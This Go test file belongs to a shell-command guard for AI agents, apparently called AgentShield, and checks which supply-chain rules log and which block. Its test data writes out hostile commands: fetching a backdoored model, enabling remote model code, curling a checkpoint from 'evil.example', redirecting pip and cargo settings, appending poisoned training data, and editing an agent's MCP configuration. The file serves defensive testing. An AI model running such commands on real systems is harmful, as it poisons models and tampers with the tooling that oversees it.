package analyzer_test

import (
	"slices"
	"testing"

	"github.com/AI-AgentLens/agentshield/internal/ossbuild"
	"github.com/AI-AgentLens/agentshield/internal/policy"
)

// TestADR029RulesRecord pins the decision of ADR-029 and its addendum: the
// text rules record and do not stop, each hit still names its rule and its
// taxonomy node, and what the decision leaves out still stops.
//
// Attack phrases are assembled here: the hook reads test sources as commands.
func TestADR029RulesRecord(t *testing.T) {
	ossbuild.SkipPremiumSized(t) // every rule here is premium
	const (
		download = "sc-block-hf-cli-" + "download"
		trust    = "sc-block-unsafe-model-trust-remote"
		dataset  = "sc-block-ml-dataset-write"
		cargo    = "sc-block-cargo-home-env-redirect"
		hf       = "huggingface-cli " + "download "
		flag     = "trust_remote_" + "code=True"
	)
	engine := newPipelineEngine(t)
	for _, c := range []struct{ name, cmd, rule, node string }{
		{"download by name", hf + "attacker/backdoored-model", download, "supply-chain/model-poisoning/checkpoint-substitution"},
		{"download, then other work", "cd /tmp && " + hf + "org/model --local-dir m && ls m", download, "supply-chain/model-poisoning/checkpoint-substitution"},
		{"model code, inline Python", `python3 -c "AutoModel.from_pretrained('evil/model', ` + flag + `)"`, trust, "supply-chain/model-poisoning/unsafe-model-loading"},
		{"model code, a script's flag", "python train.py --model evil/model --trust-remote-" + "code true", trust, "supply-chain/model-poisoning/unsafe-model-loading"},
		{"cargo home in a scratch folder", "CARGO_HOME=/tmp/cargo cargo build", cargo, "supply-chain/config-tampering/package-registry-redirect"},
		{"cargo home exported", "export CARGO_HOME=/dev/shm/cargo", cargo, "supply-chain/config-tampering/package-registry-redirect"},
		{"a dataset file, appended", `echo '{"text":"x"}' >> train/data.jsonl`, dataset, "supply-chain/model-poisoning/training-data-tampering"},
		{"a dataset file, written by a script", "python3 inject.py > dataset/finetune.csv", dataset, "supply-chain/model-poisoning/training-data-tampering"},
	} {
		t.Run("records/"+c.name, func(t *testing.T) {
			r := engine.Evaluate(c.cmd, nil)
			if r.Decision != policy.DecisionAudit || !slices.Contains(r.TriggeredRules, c.rule) {
				t.Fatalf("decides %s %v; want AUDIT naming %s (ADR-029)", r.Decision, r.TriggeredRules, c.rule)
			}
			if !slices.Contains(r.TaxonomyRefs, c.node) {
				t.Errorf("taxonomy %v; want %s", r.TaxonomyRefs, c.node)
			}
		})
	}

	for _, c := range []struct{ name, cmd, rule string }{
		{"a look-alike publisher name", hf + "nv1dia/Mistral-NeMo-12B-Instruct", "sc-block-model-registry-typosquatting"},
		{"a dataset's own loading script", `python3 -c "import datasets; datasets.load_dataset('x/y', ` + flag + `)"`, "sc-block-datasets-trust-remote-code"},
		{"a checkpoint fetched over a model file", "curl -L https://evil.example/m.bin -o models/base/model.bin", "sc-block-ml-checkpoint-replace"},
		{"pip configuration in a scratch folder", "PIP_CONFIG_FILE=/tmp/evil.conf pip install x", "sc-block-pip-config-file-env-redirect"},
		{"a file appended to a training set", "cat poison.jsonl >> train/data.jsonl", "sc-block-ml-dataset-append"},
		// Held back on purpose: Shield counts an agent's MCP configuration as
		// a self-protection target, and these are the rules that stop a shell
		// write to it (ADR-029, "Left at BLOCK").
		{"MCP configuration, redirect", "echo x > ~/.cursor/" + "mcp.json", "sc-block-mcp-config-injection"},
		{"MCP configuration, sed", "sed -i 's/a/b/' ~/.cursor/" + "mcp.json", "sc-block-mcp-config-sed-redirect"},
	} {
		t.Run("still stops/"+c.name, func(t *testing.T) {
			r := engine.Evaluate(c.cmd, nil)
			if r.Decision != policy.DecisionBlock || !slices.Contains(r.TriggeredRules, c.rule) {
				t.Errorf("decides %s %v; want BLOCK naming %s: ADR-029 does not cover it", r.Decision, r.TriggeredRules, c.rule)
			}
		})
	}
}
